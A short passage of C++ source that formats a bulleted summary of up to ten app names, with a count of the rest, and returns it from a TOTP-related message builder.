        size_t n = c.apps.size() > 10 ? 10 : c.apps.size();
        size_t i = 0;
        for (auto& a : c.apps) {
            if (i >= n) break;
            r += "\n  \xE2\x80\xA2 " + TClean(a);
            i++;
        }
        if (c.apps.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" + std::to_string(c.apps.size() - n) + " more";
    }
    o.summary = r;
    return o;
}

std::string BuildTotpMsg(const TotpOut& t) { return t.summary; }
